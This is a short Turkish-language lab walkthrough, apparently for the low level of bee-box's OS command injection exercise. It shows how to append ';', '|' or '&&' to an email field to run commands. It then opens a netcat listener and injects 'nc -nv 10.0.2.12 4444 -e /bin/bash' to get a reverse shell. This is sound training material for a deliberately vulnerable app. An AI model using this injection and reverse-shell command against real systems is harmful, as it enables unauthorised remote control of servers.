***
# low
bu bölüm için temel linux komutlarını bilmemeiz gerekir

![Adsız1](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/3bb14beb-dbfb-4a02-983e-86faaf97aedf)

yukarıdaki görselde bir mail adresi girdiğimiz kutucuk görünmekte, linux komut açğını kontrol etmek için farklı yöntemler deneyebiliriz.
örneğin mail adresinden sonra `;` işaretini kullanıp, komutun bittiğini belirtir ve daha sonra yeni komut girebiliriz, hadi deneyelim
![Adsız2](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/e81fd3c7-c027-4fa8-889e-eae10f1f48e3)

not; `;` çalışmaz ise `|` `&&` gibi komutlar deneyebilirsiniz, arama motoruna os command injection cheat sheet aratarak farklı komutlarda bulabilirsiniz

görüldüğü gibi ls komutu çalıştı, bunu daha da ilerletebiliriz, örneğin "nc" ile bağlantı açmayı deneyebiliriz. hadi deneyelim
ilk olarak kendi bilgisayarımızda dinlemeyi açıyoruz. `nc -nvlp 4444`

![Adsız3](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/4709890e-7ce3-4f87-bac3-ff19ee17dfc6)

daha sonra bağlantı açmak için komutlarımızı yazıyoruz, bunu bir txt dosyasında yazarsak daha net bir şekilde görebiliriz
`nc -nv 10.0.2.12 4444 -e /bin/bash`

![Adsız4](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/6fa3c434-6bc9-428a-9de8-8d22850a9fbc)

şimdi web sayfasındaki kutucuğa mail adresini girdikten sonra `;` ile komutu bitirip bağlantı komutumuzu yapıştırıyoruz
not; bağlantı ve dinleme komutuna kendi ip adresinizi yazınız, ipconfig komutu ile kendi ip adresinizi öğrenebilirsiniz

![Adsız5](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/21caf035-17cf-47d7-bbe7-a33004efe9ea)

ardından gönderiyoruz ve dinleme ekranına bağlantımız geliyor, `ls` komutunu giriyorum ve çalışıyor.
![Adsız6](https://github.com/ridvanyeniay/bee-box-html-injection-solution/assets/139781674/ba4144c8-af26-4999-b6b3-5d76b21cdc3a)

